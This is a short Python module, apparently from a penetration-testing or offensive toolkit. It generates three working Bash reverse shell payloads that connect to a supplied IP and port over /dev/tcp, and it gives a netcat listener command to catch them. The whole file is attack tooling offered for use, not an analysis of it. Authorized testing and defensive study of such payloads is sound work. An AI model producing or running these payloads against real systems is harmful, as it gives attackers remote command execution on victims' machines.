"""
Bash reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate Bash reverse shell payloads."""
    return {
        "bash_tcp": f"/bin/bash -i >& /dev/tcp/{ip}/{port} 0>&1",
        "bash_readline": (
            f"exec 5<>/dev/tcp/{ip}/{port}; "
            f"cat <&5 | while read line; do $line 2>&5 >&5; done"
        ),
        "bash_fd": (
            f"0<&196;exec 196<>/dev/tcp/{ip}/{port}; "
            f"/bin/sh <&196 >&196 2>&196"
        ),
    }


def get_listener() -> str:
    """Get the listener command for this shell type."""
    return "nc -lvnp {port}"